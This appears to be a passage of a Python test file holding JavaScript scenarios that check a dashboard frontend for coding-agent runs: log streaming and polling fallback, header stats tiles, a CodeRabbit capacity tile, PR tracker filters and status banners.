const sEnd = sovaOutputStream(rEnd);
sEnd.start(21, 'paused');
const esEnd = FakeEventSource.all[FakeEventSource.all.length - 1];
esEnd.emit('connected', '{"seq": 0}');
await settle(); await settle();
esEnd.emit('output', 'kept line');
globalThis.__run21 = ['kept line'];
const sourcesBeforeDone = FakeEventSource.all.length;
const fetchesBeforeDone = fetches.length;
esEnd.emit('done', '');
await settle(); await settle();
out.doneLivePollUrls = fetches.slice(fetchesBeforeDone);
const fetchesAfterDone = fetches.length;
sEnd.ensure(21, 'paused'); sEnd.ensure(21, 'running');
await settle();
out.doneEnsureFetches = fetches.length - fetchesAfterDone;
out.doneEnsureNewSources = FakeEventSource.all.length - sourcesBeforeDone;
out.doneKeepsLines = textsOf(paneEnd);
// The status push then says finished: the next read is the last.
const timersBeforeFinish = timers.length;
sEnd.ensure(21, 'done');
timers[timers.length - 1].fn();
await settle(); await settle();
out.doneFinalReschedules = timers.length - timersBeforeFinish;
sEnd.stop();

// A run read once as finished whose status becomes live again under the same run id (a restart of a failed or
// stopped run) is streamed again, and its new lines render.
const paneRe = new FakePane(); const rRe = sovaOutputRenderer(); rRe.setTarget(paneRe);
const sRe = sovaOutputStream(rRe);
sRe.start(9, 'failed');
await settle(); await settle();
const sourcesBeforeRestart = FakeEventSource.all.length;
sRe.ensure(9, 'running');
out.restartNewSources = FakeEventSource.all.length - sourcesBeforeRestart;
const esRe = FakeEventSource.all[FakeEventSource.all.length - 1];
esRe.emit('connected', '{"seq": 2}');
await settle(); await settle();
esRe.emit('output', 'after restart');
out.restartTexts = textsOf(paneRe);
sRe.stop();

// A run past the 5000-line deque whose stream ends while the page still shows it live: the read that follows starts
// at line 0 (a count of drawn lines is no valid `since` for the evicted snapshot) and duplicates nothing.
const paneEv = new FakePane(); const rEv = sovaOutputRenderer(); rEv.setTarget(paneEv);
const sEv = sovaOutputStream(rEv);
sEv.start(31, 'running');
const esEv = FakeEventSource.all[FakeEventSource.all.length - 1];
esEv.emit('connected', '{"seq": 6000}');
await settle(); await settle();
const fetchesBeforeEvDone = fetches.length;
esEv.emit('done', '');
await settle(); await settle();
out.evictedPollUrls = fetches.slice(fetchesBeforeEvDone);
out.evictedHeld = rEv.count();
out.evictedTotal = rEv.total();
out.evictedFirst = textsOf(paneEv.folds[0].body)[0];
sEv.stop();

// A long finished run is read in one pass: one redraw, capped at the lines the renderer holds.
const paneBig = new FakePane(); const rBigRun = sovaOutputRenderer(); rBigRun.setTarget(paneBig);
const sBig = sovaOutputStream(rBigRun);
sBig.start(41, 'done');
const clearsAfterStart = paneBig.clears;
await settle(); await settle();
out.bigRunRedraws = paneBig.clears - clearsAfterStart;
out.bigRunHeld = rBigRun.count();
out.bigRunTotal = rBigRun.total();
sBig.stop();

// A live run past the 5000-line deque whose stream fails over to polling. The server counts `since` in lifetime lines
// while the agent is in memory, so the cursor is its `seq`: new lines are appended once, none dropped.
const life = Array.from({ length: 6000 }, (_, i) => 'life ' + i);
globalThis.__life = life;
globalThis.__onFetch = (url) => {
  fetches.push(url);
  if (url.includes('/agents/51/')) {
    const since = Number(/since=(\d+)/.exec(url)[1]);
    const held = globalThis.__life.slice(-5000);
    const evicted = globalThis.__life.length - held.length;
    const lines = held.slice(Math.max(0, since - evicted));
    return Promise.resolve({ lines, times: [], total: since + lines.length, seq: globalThis.__life.length });
  }
  return Promise.resolve({ lines: [], times: [], total: 0, seq: 0 });
};
const paneLife = new FakePane(); const rLife = sovaOutputRenderer(); rLife.setTarget(paneLife);
const sLife = sovaOutputStream(rLife);
sLife.start(51, 'running');
const esLife = FakeEventSource.all[FakeEventSource.all.length - 1];
esLife.emit('connected', '{"seq": 6000}');
await settle(); await settle();
esLife.emit('gap', '');
await settle(); await settle();
globalThis.__life = life.concat(['life 6000', 'life 6001', 'life 6002']);
const fetchesBeforeLife = fetches.length;
timers[timers.length - 1].fn();
await settle(); await settle();
globalThis.__life = globalThis.__life.concat(['life 6003']);
timers[timers.length - 1].fn();
await settle(); await settle();
out.lifePollUrls = fetches.slice(fetchesBeforeLife);
out.lifeHeld = rLife.count();
const lifeTexts = allTexts(paneLife);
out.lifeLast = lifeTexts.slice(-4);
out.lifeDistinct = new Set(lifeTexts).size === lifeTexts.length;
sLife.stop();

// A paused run whose stream the server ends while its agent leaves memory with a different stored line count than the
// buffer held: the read after it re-reads from line 0 (a stored line number is no index into the buffer), draws each
// stored line once, ends the chain, and ensure() then leaves the pane alone until the status changes.
globalThis.__mem = true;
globalThis.__stored = Array.from({ length: 12003 }, (_, i) => 'st ' + i);
globalThis.__onFetch = (url) => {
  fetches.push(url);
  if (url.includes('/agents/52/')) {
    const since = Number(/since=(\d+)/.exec(url)[1]);
    if (globalThis.__mem) {
      const held = globalThis.__stored.slice(0, 12000).slice(-5000);
      const lines = held.slice(Math.max(0, since - 7000));
      return Promise.resolve({ lines, times: [], total: since + lines.length, seq: 12000 });
    }
    const lines = globalThis.__stored.slice(since);
    return Promise.resolve({ lines, times: [], total: since + lines.length, seq: null });
  }
  return Promise.resolve({ lines: [], times: [], total: 0, seq: 0 });
};
const paneGone = new FakePane(); const rGone = sovaOutputRenderer(); rGone.setTarget(paneGone);
const sGone = sovaOutputStream(rGone);
sGone.start(52, 'paused');
const esGone = FakeEventSource.all[FakeEventSource.all.length - 1];
esGone.emit('connected', '{"seq": 12000}');
await settle(); await settle();
esGone.emit('done', '');
await settle(); await settle();
out.goneHeldInMemory = rGone.count();
const fetchesBeforeLeave = fetches.length;
globalThis.__mem = false;
timers[timers.length - 1].fn();
await settle(); await settle();
out.gonePollUrls = fetches.slice(fetchesBeforeLeave);
out.goneHeld = rGone.count();
out.goneTotal = rGone.total();
const goneTexts = allTexts(paneGone);
out.goneDistinct = new Set(goneTexts).size === goneTexts.length;
out.goneLast = goneTexts.slice(-3);
const timersAfterGone = timers.length;
const clearsAfterGone = paneGone.clears;
const fetchesAfterGone = fetches.length;
const sourcesAfterGone = FakeEventSource.all.length;
sGone.ensure(52, 'paused'); sGone.ensure(52, 'paused');
await settle();
out.goneEnsureFetches = fetches.length - fetchesAfterGone;
out.goneEnsureClears = paneGone.clears - clearsAfterGone;
out.goneEnsureSources = FakeEventSource.all.length - sourcesAfterGone;
out.goneEnsureTimers = timers.length - timersAfterGone;
sGone.ensure(52, 'running');
out.goneResumeSources = FakeEventSource.all.length - sourcesAfterGone;
sGone.stop();

// The same for a run that was never in memory: server `done`, one idle read, then ensure() twice changes nothing.
globalThis.__onFetch = (url) => {
  fetches.push(url);
  return Promise.resolve({ lines: [], times: [], total: 0, seq: null });
};
const paneIdle = new FakePane(); const rIdle = sovaOutputRenderer(); rIdle.setTarget(paneIdle);
const sIdle = sovaOutputStream(rIdle);
sIdle.start(53, 'paused');
const esIdle = FakeEventSource.all[FakeEventSource.all.length - 1];
esIdle.emit('connected', '{}');
await settle(); await settle();
esIdle.emit('done', '');
await settle(); await settle();
const idleTimers = timers.length;
const idleFetches = fetches.length;
const idleClears = paneIdle.clears;
const idleSources = FakeEventSource.all.length;
sIdle.ensure(53, 'paused'); sIdle.ensure(53, 'paused');
await settle();
out.idleNewFetches = fetches.length - idleFetches;
out.idleNewClears = paneIdle.clears - idleClears;
out.idleNewSources = FakeEventSource.all.length - idleSources;
out.idleNewTimers = timers.length - idleTimers;
sIdle.stop();

// A tab return on a polling chain whose agent left memory while the tab was hidden: the chain's own memory of which
// numbering the cursor is in is reset on resume, so the cursor (a lifetime seq) must not be sent as a stored line
// number. The resume reads the whole run again and draws each line once.
globalThis.__mem = true;
globalThis.__onFetch = (url) => {
  fetches.push(url);
  if (url.includes('/agents/52/')) {
    const since = Number(/since=(\d+)/.exec(url)[1]);
    if (globalThis.__mem) {
      const held = globalThis.__stored.slice(0, 12000).slice(-5000);
      const lines = held.slice(Math.max(0, since - 7000));
      return Promise.resolve({ lines, times: [], total: since + lines.length, seq: 12000 });
    }
    const lines = globalThis.__stored.slice(since);
    return Promise.resolve({ lines, times: [], total: since + lines.length, seq: null });
  }
  return Promise.resolve({ lines: [], times: [], total: 0, seq: 0 });
};
const paneTab = new FakePane(); const rTab = sovaOutputRenderer(); rTab.setTarget(paneTab);
const sTab = sovaOutputStream(rTab);
sTab.start(52, 'paused');
const esTab = FakeEventSource.all[FakeEventSource.all.length - 1];
esTab.emit('connected', '{"seq": 12000}');
await settle(); await settle();
esTab.emit('done', '');
await settle(); await settle();
doc.hidden = true; fire();
globalThis.__mem = false;
const fetchesBeforeReturn = fetches.length;
doc.hidden = false; fire();
await settle(); await settle();
out.tabReturnUrls = fetches.slice(fetchesBeforeReturn);
const tabTexts = allTexts(paneTab);
out.tabReturnDistinct = new Set(tabTexts).size === tabTexts.length;
out.tabReturnLast = tabTexts.slice(-3);
out.tabReturnTotal = rTab.total();
sTab.stop();

process.stdout.write(JSON.stringify(out));
"""


# The Work header's "N running" and agent limit: the running count is the pool's (board.agents.running), and the
# limit is one settingStepper for max_parallel_agents built at init, then updated in place on each board load.
_AGENT_LIMIT_SCENARIO = r"""
const els = {};
const baseGetElementById = doc.getElementById;
doc.getElementById = (id) => {
  if (id === 'hdr-agents-running' || id === 'hdr-agents-limit') {
    return els[id] ||= { textContent: '', children: [], appendChild(c) { this.children.push(c); } };
  }
  return baseGetElementById(id);
};
const setTextStart = appSrc.indexOf('function setText(');
new Function('document', appSrc.slice(setTextStart, appSrc.indexOf('\n}\n', setTextStart) + 2)
  + '; globalThis.setText = setText;')(doc);
const made = [];
const setValues = [];
globalThis.settingStepper = (key, opts) => {
  made.push({ key, value: opts.value, min: opts.min, step: opts.step });
  return { key, opts, sovaSetValue: (v) => setValues.push(v) };
};
const header = await import(pathToFileURL(path.join(staticDir, 'js', 'pages', 'work', 'header.js')).href);
header.init();
header.renderHeader({ agents: { running: 2, limit: 4 } });
out.running = els['hdr-agents-running'].textContent;
out.made = made;
out.mounted = els['hdr-agents-limit'].children.length;
header.renderHeader({ agents: { running: 1, limit: 3 } });
out.runningAfterPoll = els['hdr-agents-running'].textContent;
out.madeAfterPoll = made.length;
out.setValues = setValues.slice();
// A save completed while the next board load was in flight: that load's limit may predate the save and is not shown.
header.renderHeader({ agents: { running: 0, limit: 2 } }, true);
out.runningAfterStalePoll = els['hdr-agents-running'].textContent;
out.setValuesAfterStalePoll = setValues.slice();
process.stdout.write(JSON.stringify(out));
"""


# The Work header's success, merged and spend tiles: figures and week-over-week wording from GET /overview/stats.
_HEADER_STATS_SCENARIO = r"""
const els = {};
const stub = (id) => els[id] ||= {
  textContent: '', attrs: {}, classes: new Set(), children: [], appendChild(c) { this.children.push(c); },
  setAttribute(k, v) { this.attrs[k] = v; }, removeAttribute(k) { delete this.attrs[k]; },
  classList: { toggle: (c, on) => { on ? els[id].classes.add(c) : els[id].classes.delete(c); } },
  firstElementChild: { style: {} },
};
doc.getElementById = (id) => (id.startsWith('hdr-') ? stub(id) : null);
const setTextStart = appSrc.indexOf('function setText(');
new Function('document', appSrc.slice(setTextStart, appSrc.indexOf('\n}\n', setTextStart) + 2)
  + '; globalThis.setText = setText;')(doc);
const header = await import(pathToFileURL(path.join(staticDir, 'js', 'pages', 'work', 'header.js')).href);
const win = (o) => Object.assign({ rated: 20, success: 15, failure: 5, paused_by_sova: 1, stopped_by_user: 2,
  success_rate: 0.75 }, o);
const stats = (o) => Object.assign({
  timezone: { name: 'Europe/Prague', abbreviation: 'CET' },
  spend: { today_usd: 3.5, week_usd: 62, previous_week_usd: 80, month_usd: 1356, month_daily_usd: 45.2,
    unfinished_usd: 19, unfinished_share: 0.06 },
  outcomes: { week: win({}), previous_week: win({ success_rate: 0.7 }), month: win({ success_rate: 0.8 }),
    developer: { week: win({ rated: 63, success: 59, success_rate: 0.9365 }),
      previous_week: win({ success_rate: 0.83 }) },
    paused_reasons: { runaway_guard: 1 } },
  merged: { status: 'ok', count: 6, previous_count: 4, bots_left_out: 2, with_sova_run: 5, cost_per_pr_usd: 10.333,
    previous_cost_per_pr_usd: 20 },
}, o);
const snap = (id) => ({
  text: els[id].textContent, classes: [...els[id].classes].sort(), tip: els[id].attrs['data-tooltip'] });
const ids = ['hdr-spend', 'hdr-spend-detail-text', 'hdr-spend-detail-trend', 'hdr-spend-tile', 'hdr-success',
  'hdr-success-count', 'hdr-success-detail-text', 'hdr-success-detail-trend', 'hdr-success-tile', 'hdr-merged',
  'hdr-merged-count-text', 'hdr-merged-count-trend', 'hdr-merged-detail-text', 'hdr-merged-detail-trend',
  'hdr-merged-tile'];
const all = () => Object.fromEntries(ids.map((id) => [id, snap(id)]));
header.renderStats(stats({}));
out.normal = all();
out.mergedHidden = els['hdr-merged-tile'].hidden;
header.renderStats(stats({
  outcomes: { week: win({ rated: 4, success: 3, success_rate: null }), previous_week: win({ success_rate: 0 }),
    month: win({ rated: 4, success: 3, success_rate: null }),
    developer: { week: win({ rated: 2, success: 1, success_rate: null }), previous_week: win({ success_rate: null }) },
    paused_reasons: {} },
  spend: { today_usd: 0, week_usd: 0, previous_week_usd: null, month_usd: 0, month_daily_usd: 0, unfinished_usd: 0,
    unfinished_share: null },
  merged: { status: 'ok', count: 0, previous_count: 0, bots_left_out: 0, with_sova_run: 0, cost_per_pr_usd: null,
    previous_cost_per_pr_usd: null },
}));
out.sparse = all();
header.renderStats(stats({ merged: { status: 'unavailable' } }));
out.unavailable = all();
header.renderStats(stats({ merged: { status: 'unsupported' } }));
out.unsupportedHidden = els['hdr-merged-tile'].hidden;
out.unsupportedSpendTip = els['hdr-spend-tile'].attrs['data-tooltip'];
out.trends = [
  header.trend(75, 72, true, String), header.trend(60, 72, true, String), header.trend(5, 0, true, String),
  header.trend(5, 5, true, String), header.trend(62, 80, false, String), header.trend(90, 80, false, String),
  header.trend(5, null, true, String), header.trend(93, 90, true, (v) => v + '%', ' the week before'),
  header.trend(26, 36, true, String, ' the week before'),
];
process.stdout.write(JSON.stringify(out));
"""


# The Work header's CodeRabbit tile: shown only when CodeRabbit is configured, remaining capacity with a bar.
_HEADER_CODERABBIT_SCENARIO = r"""
const els = {};
const stub = (id) => els[id] ||= {
  textContent: '', hidden: false, attrs: {}, classes: new Set(),
  setAttribute(k, v) { this.attrs[k] = v; }, removeAttribute(k) { delete this.attrs[k]; },
  classList: { toggle: (c, on) => { on ? els[id].classes.add(c) : els[id].classes.delete(c); } },
  firstElementChild: { style: {} }, appendChild() {},
};
doc.getElementById = (id) => (id.startsWith('hdr-') ? stub(id) : null);
const setTextStart = appSrc.indexOf('function setText(');
new Function('document', appSrc.slice(setTextStart, appSrc.indexOf('\n}\n', setTextStart) + 2)
  + '; globalThis.setText = setText;')(doc);
let reply = null;
let socket = null;
globalThis.subscribeSovaSocket = (opts) => { socket = opts; };
globalThis.apiUrl = (p) => p;
globalThis.fetchAPI = async () => { if (reply instanceof Error) throw reply; return reply; };
const baseSwitch = globalThis.settingSwitch;
globalThis.settingSwitch = (key, opts) => Object.assign(
  baseSwitch ? baseSwitch(key, opts) : {}, { key, label: opts.label });
for (const id of ['hdr-coderabbit-switch', 'hdr-supervisor-switch']) {
  stub(id).children = [];
  els[id].appendChild = (c) => { els[id].children.push(c); };
}
const header = await import(pathToFileURL(path.join(staticDir, 'js', 'pages', 'work', 'header.js')).href);
header.init();
out.switchHost = els['hdr-coderabbit-switch'].children.map((c) => [c.key, c.label]);
const body = (o) => Object.assign({ enabled: true, configured: true, reviews_in_window: 0, reviews_per_hour: 1,
  slot_free: true, next_available_minutes: null, stars: 3, auto_review_eligible: false,
  limit_from_10_stars: 4 }, o);
const show = async (o) => {
  reply = o;
  socket.onOpen();
  await tick();
  return {
    hidden: els['hdr-coderabbit-tile'].hidden, number: els['hdr-coderabbit'].textContent,
    numberHidden: els['hdr-coderabbit'].hidden, of: els['hdr-coderabbit-of'].textContent,
    peach: els['hdr-coderabbit'].classes.has('text-accent-peach'),
    width: els['hdr-coderabbit-bar'].firstElementChild.style.width,
    usedUp: els['hdr-coderabbit-bar'].classes.has('is-used-up'), barHidden: els['hdr-coderabbit-bar'].hidden,
    tip: els['hdr-coderabbit-tile'].attrs['data-tooltip'],
  };
};
out.below10 = await show(body({}));
out.below10Used = await show(body({ reviews_in_window: 1, next_available_minutes: 12.2 }));
out.eligible = await show(body({ stars: 25, auto_review_eligible: true, reviews_per_hour: 4, reviews_in_window: 1 }));
out.unlimited = await show(body({ reviews_per_hour: 0, reviews_in_window: 7 }));
out.unknownStars = await show(body({ stars: null }));
out.paid = await show(body({ stars: null, auto_review_eligible: true, reviews_per_hour: 5 }));
out.explicit8 = await show(body({ reviews_per_hour: 8, limit_is_explicit: true }));
out.explicit0 = await show(body({ reviews_per_hour: 0, limit_is_explicit: true, stars: null }));
out.explicitEligible = await show(body({ reviews_per_hour: 2, limit_is_explicit: true, stars: 40,
  auto_review_eligible: true }));
out.ossBelow10 = await show(body({ limit_scales_with_stars: true, limit_from_10_stars: 1 }));
out.ossEligible = await show(body({ stars: 50, auto_review_eligible: true, reviews_per_hour: 5,
  limit_from_10_stars: 1 }));
await show(body({ reviews_in_window: 1 }));
out.failedAfterShown = await show(new Error('offline'));
out.notTracked = await show({ enabled: false, configured: true });
out.notConfigured = await show({ enabled: false, configured: false });
out.failed = await show(new Error('offline'));
process.stdout.write(JSON.stringify(out));
"""


# The first open of a running agent's logs backfills like a tab return does: the stream's lines are held until the
# snapshot of everything written before it connected has been rendered.
_LOG_FIRST_OPEN_SCENARIO = r"""
let release;
const backfillUrls = [];
globalThis.__onFetch = (url) => {
  if (url.includes('/output?since=0')) {
    backfillUrls.push(url);
    return new Promise((resolve) => { release = resolve; });
  }
  return Promise.reject(new Error('offline'));
};

viewerModule._autoOpenLogsIfIdle(7);
const stream = FakeEventSource.all[0];
out.backfillBeforeConnected = backfillUrls.length;
// Two lines were buffered when the stream subscribed; the snapshot, read later, holds three.
stream.emit('connected', '{"seq": 2}');
await tick();
out.backfillAfterConnected = backfillUrls.length;
stream.emit('output', 'l3');
out.heldWhileInFlight = texts();
release({ lines: ['l1', 'l2', 'l3'], total: 3, seq: 3 });
await tick(); await tick();
out.afterBackfill = texts();
stream.emit('output', 'l4');
out.afterLive = texts();
process.stdout.write(JSON.stringify(out));
"""

# A group collapsed on first render must expand on the first click and collapse on the next.
_PR_GROUP_TOGGLE_SCENARIO = r"""
globalThis.safeStorageGet = () => null;
globalThis.safeStorageSet = () => {};
globalThis.fetch = () => Promise.resolve({
  ok: true,
  json: () => Promise.resolve({ prs: [{
    number: 1, title: 'wip', computed_state: 'draft', ci_status: 'pending', age_seconds: 60,
    state_label: 'Draft PR', state_color: 'gray', is_draft: true,
  }] }),
});
const list = {
  html: '', style: {},
  classList: { add() {}, remove() {}, toggle() {}, contains: () => false },
  get innerHTML() { return this.html; }, set innerHTML(v) { this.html = v; },
};
const groups = {};
// A group's content element, built from the markup the module rendered: its class list, and whether a bare
// `hidden` attribute (which no class toggle can clear) was rendered on it.
const groupEl = (id) => {
  if (groups[id]) return groups[id];
  const match = new RegExp('<div id="pr-group-' + id + '"([^>]*)>').exec(list.html);
  if (!match) return null;
  const classes = new Set(/class="([^"]*)"/.exec(match[1])[1].split(/\s+/));
  const bareHidden = /\shidden[\s>]/.test(match[1].replace(/class="[^"]*"/, ''));
  groups[id] = {
    style: {}, setAttribute() {},
    classList: {
      contains: (c) => classes.has(c),
      add: (c) => classes.add(c),
      remove: (c) => classes.delete(c),
    },
    visible: () => !classes.has('hidden') && !bareHidden,
  };
  return groups[id];
};
const baseGetElementById = doc.getElementById;
doc.getElementById = (id) => {
  if (id === 'pr-tracker-list') return list;
  const match = /^pr-group-(.+)$/.exec(id);
  if (match && !id.endsWith('-arrow') && !id.startsWith('pr-group-toggle-')) return groupEl(match[1]);
  return baseGetElementById(id);
};
const clickHandlers = [];
doc.body.addEventListener = (type, fn) => { if (type === 'click') clickHandlers.push(fn); };
(await load('actions')).init();
const polled = [];
globalThis.visibilityAwarePoll = (fn) => { polled.push(fn); return { id: null }; };
(await load('pr-tracker')).init();
await polled[0]();

const toggle = () => {
  const attrs = { 'data-action': 'toggle-pr-group', 'data-args': JSON.stringify(['draft-in-progress']) };
  const node = { getAttribute: (n) => attrs[n] ?? null };
  const event = { target: { closest: () => node }, stopPropagation() {} };
  clickHandlers.forEach((fn) => fn(event));
};
out.rendered = list.html.includes('pr-group-draft-in-progress');
const group = groupEl('draft-in-progress');
out.visible = [group.visible()];
for (let i = 0; i < 3; i++) { toggle(); out.visible.push(group.visible()); }
process.stdout.write(JSON.stringify(out));
"""

# Storage that throws (blocked cookies, some private-browsing modes) must not stop a module from evaluating:
# one that throws while the import graph loads leaves no init() running and the whole page blank.
_THROWING_STORAGE_SCENARIO = r"""
const blocked = () => { throw new Error('SecurityError'); };
globalThis.localStorage = { getItem: blocked, setItem: blocked };
globalThis.sessionStorage = globalThis.localStorage;
const storageStart = appSrc.indexOf('function safeStorageGet(');
const storageEnd = appSrc.indexOf('\n}\n', appSrc.indexOf('function safeStorageSet(')) + 3;
new Function(appSrc.slice(storageStart, storageEnd)
  + '; globalThis.safeStorageGet = safeStorageGet; globalThis.safeStorageSet = safeStorageSet;')();
for (const name of ['pr-tracker', '../work/board']) {
  try {
    await import(pathToFileURL(path.join(dir, name + '.js')).href + '?throwing-storage');
    out[name] = 'evaluated';
  } catch (e) { out[name] = String(e); }
}
process.stdout.write(JSON.stringify(out));
"""

# The interrupted-runs banner must load on page load and on tab return even when the status socket never opens.
_INTERRUPTED_WITHOUT_SOCKET_SCENARIO = r"""
const pollStart = appSrc.indexOf('function visibilityAwarePoll(');
const pollEnd = appSrc.indexOf('\n}\n', pollStart) + 3;
globalThis.visibilityAwarePoll = new Function(
  'document', 'setInterval', 'clearInterval', appSrc.slice(pollStart, pollEnd) + '; return visibilityAwarePoll;',
)(doc, () => 1, () => {});
const urls = [];
globalThis.__onFetch = (url) => {
  urls.push(url);
  if (url.includes('/agents/interrupted')) return Promise.resolve({ interrupted: [] });
  return Promise.reject(new Error('offline'));
};
const interruptedFetches = () => urls.filter((u) => u.includes('/agents/interrupted')).length;
// The stub createSovaStatusChannel never calls onOpen, which is what a socket that cannot connect looks like.
(await load('live-status')).init();
await tick();
out.afterLoad = interruptedFetches();
doc.hidden = true; fire();
doc.hidden = false; fire();
await tick();
out.afterTabReturn = interruptedFetches();
process.stdout.write(JSON.stringify(out));
"""

# An interrupted run whose outcome could not be verified carries its validation reason; the banner names it rather
# than blaming a dashboard restart, which stays the wording for a run that has no reason.
_INTERRUPTED_REASON_SCENARIO = r"""
const banner = { innerHTML: '', classList: { add() {}, remove() {} } };
const baseGetElementById = doc.getElementById;
doc.getElementById = (id) => (id === 'interrupted-banner' ? banner : baseGetElementById(id));
let interrupted = [];
globalThis.__onFetch = (url) => (url.includes('/agents/interrupted')
  ? Promise.resolve({ interrupted, total: interrupted.length })
  : Promise.reject(new Error('offline')));
const live = await load('live-status');
interrupted = [{ id: 1, issue_number: '7', role: 'command:address-pr', pr_number: 9, started_at: null,
  outcome_unverified: true, error_message: 'address-pr outcome unverified: PR head baseline was unavailable <b>' }];
await live.checkInterrupted();
out.withReason = banner.innerHTML;
interrupted = [{ id: 2, issue_number: '8', role: 'developer', pr_number: null, started_at: null, error_message: null }];
await live.checkInterrupted();
out.withoutReason = banner.innerHTML;
interrupted = [{ id: 3, issue_number: '9', role: 'developer', pr_number: null, started_at: null,
  error_message: "Stale run recovered on startup (was 'developing')" }];
await live.checkInterrupted();
out.sweepInterrupted = banner.innerHTML;
process.stdout.write(JSON.stringify(out));
"""

# The memory banner follows the resource widget's readings, so a cause that changes at the same level is redrawn.
_MEMORY_BANNER_SCENARIO = r"""
const classes = new Set(['hidden']);
const banner = { innerHTML: '', classList: { add: (c) => classes.add(c), remove: (c) => classes.delete(c) } };
const baseGetElementById = doc.getElementById;
doc.getElementById = (id) => (id === 'memory-pressure-banner' ? banner : baseGetElementById(id));
const polls = {};
globalThis.visibilityAwarePoll = (fn) => { polls[fn.name] = fn; };
let fetches = 0;
const sample = (memory_pressure, memory_pressure_reason, memory_available_gb) => ({
  available: true, system: { memory_pressure, memory_pressure_reason, memory_available_gb } });
globalThis.__onFetch = (url) => {
  if (!url.includes('/resources/system/metrics')) return Promise.reject(new Error('offline'));
  fetches += 1;
  return Promise.resolve(sample('critical', 'system_pressure', 8));
};
(await load('live-status')).init();
polls.checkMemoryPressure();
await tick();
out.seeded = [!classes.has('hidden'), banner.innerHTML];
out.drawn = [['critical', 'low_available', 0.5], ['critical', 'both', 0.5], ['critical', 'system_pressure', 8],
  ['warning', 'low_available', 2], ['ok', 'none', 8]].map((args) => {
  window._sovaSystemMetrics = { data: sample(...args), ts: Date.now() };
  polls.checkMemoryPressure();
  return [!classes.has('hidden'), banner.innerHTML];
});
out.fetches = fetches;
process.stdout.write(JSON.stringify(out));
"""


# The server reports a line it dropped for a slow reader as a "gap" event. The viewer must stop trusting the stream
# (the sequence arithmetic would be short by the dropped lines) and re-read the run from line 0 by polling.
_LOG_GAP_SCENARIO = r"""
const resolvers = [];
globalThis.__onFetch = (url) => {
  if (url.includes('/output?since=0')) return new Promise((resolve) => resolvers.push(resolve));
  return Promise.reject(new Error('offline'));
};

viewerModule._autoOpenLogsIfIdle(7);
const stream = FakeEventSource.all[0];
stream.emit('connected', '{"seq": 2}');
await tick();
out.backfillsBeforeGap = resolvers.length;
stream.emit('output', 'held-1');
stream.emit('gap', '{}');
out.streamClosed = stream.closed;
// The snapshot of the abandoned reconcile lands after the gap and must not be rendered over the re-read.
resolvers[0]({ lines: ['stale-1', 'stale-2'], total: 2, seq: 2 });
await tick(); await tick();
out.afterStaleSnapshot = texts();
out.rereadStarted = resolvers.length;
resolvers[1]({ lines: ['all-1', 'all-2', 'all-3'], total: 3 });
await tick();
out.afterReread = texts();
process.stdout.write(JSON.stringify(out), () => process.exit(0));
"""

# "connected" is what releases the held lines. A buffering proxy can delay it indefinitely without any error event,
# so the viewer gives the stream up for polling after a short wait instead of showing an empty panel for good.
_LOG_FAKE_WAIT_TIMER = r"""
const timers = [];
const realSetTimeout = globalThis.setTimeout;
globalThis.setTimeout = (fn, ms, ...rest) => {
  if (ms !== 3000) return realSetTimeout(fn, ms, ...rest);
  const handle = { ms, fn };
  timers.push(handle);
  return handle;
};
const realClearTimeout = globalThis.clearTimeout;
globalThis.clearTimeout = (handle) => {
  if (handle && handle.fn) handle.cleared = true;
  else realClearTimeout(handle);
};
const resolvers = [];
globalThis.__onFetch = (url) => {
  if (url.includes('/output?since=0')) return new Promise((resolve) => resolvers.push(resolve));
  return Promise.reject(new Error('offline'));
};
// What the browser does when the wait elapses, unless "connected" already cancelled it.
const fireWait = (i) => { if (!timers[i].cleared) timers[i].fn(); };
"""

_LOG_CONNECT_TIMEOUT_SCENARIO = (
    _LOG_FAKE_WAIT_TIMER
    + r"""
viewerModule._autoOpenLogsIfIdle(7);
const silent = FakeEventSource.all[0];
out.waitMs = timers[0].ms;
out.fetchesBeforeWait = resolvers.length;
fireWait(0);
out.silentStreamClosed = silent.closed;
out.fetchesAfterWait = resolvers.length;
resolvers[0]({ lines: ['a', 'b'], total: 2 });
await tick();
out.silentRendered = texts();
process.stdout.write(JSON.stringify(out), () => process.exit(0));
"""
)

_LOG_CONNECT_IN_TIME_SCENARIO = (
    _LOG_FAKE_WAIT_TIMER
    + r"""
viewerModule._autoOpenLogsIfIdle(7);
const live = FakeEventSource.all[0];
live.emit('connected', '{"seq": 0}');
out.waitCancelled = timers[0].cleared === true;
fireWait(0);
out.liveStreamClosed = live.closed;
await tick();
resolvers[0]({ lines: ['a'], total: 1, seq: 1 });
await tick(); await tick();
live.emit('output', 'b');
out.rendered = texts();
process.stdout.write(JSON.stringify(out), () => process.exit(0));
"""
)

# The PR tracker never paints "No open PRs" over a failed or not yet loaded list, the Mine filter included.
_PR_TRACKER_FAILED_LOAD_SCENARIO = r"""
const list = {
  html: '', style: {},
  classList: { add() {}, remove() {}, toggle() {}, contains: () => false },
  get innerHTML() { return this.html; }, set innerHTML(v) { this.html = v; },
};
const baseGetElementById = doc.getElementById;
const panel = { getAttribute: (n) => (n === 'data-github-user' ? 'octocat' : null) };
doc.getElementById = (id) => (id === 'pr-tracker-list' ? list : id === 'pr-tracker' ? panel : baseGetElementById(id));
const clickHandlers = [];
doc.body.addEventListener = (type, fn) => { if (type === 'click') clickHandlers.push(fn); };
(await load('actions')).init();
const polled = [];
globalThis.visibilityAwarePoll = (fn) => { polled.push(fn); return { id: null }; };
let prsOk = false;
globalThis.fetch = (url) => {
  if (url.includes('/prs/open')) {
    return prsOk
      ? Promise.resolve({ ok: true, json: () => Promise.resolve({ prs: [{
          number: 1, title: 'wip', computed_state: 'draft', ci_status: 'pending', age_seconds: 60,
          state_label: 'Draft PR', state_color: 'gray', is_draft: true, author: 'octocat',
        }] }) })
      : Promise.reject(new Error('github is down'));
  }
  return Promise.resolve({
    ok: true,
    json: () => Promise.resolve({ items: [], github_user: 'octocat', slots_available: 1, max_concurrent: 2 }),
  });
};
console.warn = () => {};
(await load('pr-tracker')).init();
const loadPrs = polled[0];
const click = (action, args) => {
  const attrs = { 'data-action': action, 'data-args': JSON.stringify(args) };
  const node = { getAttribute: (n) => attrs[n] ?? null };
  clickHandlers.forEach((fn) => fn({ target: { closest: () => node }, stopPropagation() {} }));
};

click('set-pr-filter', ['mine']);
out.beforeAnyLoad = list.html;
await loadPrs();
out.afterFailedLoad = list.html;
click('set-pr-filter', ['mine']);
out.afterFilterClickOverFailure = list.html;
prsOk = true;
await loadPrs();
out.afterRecovery = list.html.includes('pr-group-draft-in-progress');
process.stdout.write(JSON.stringify(out));
"""


# The PR tracker's Mine filter keeps a PR the user authored or is assigned to, once each, in any letter case.
_PR_TRACKER_MINE_SCENARIO = r"""
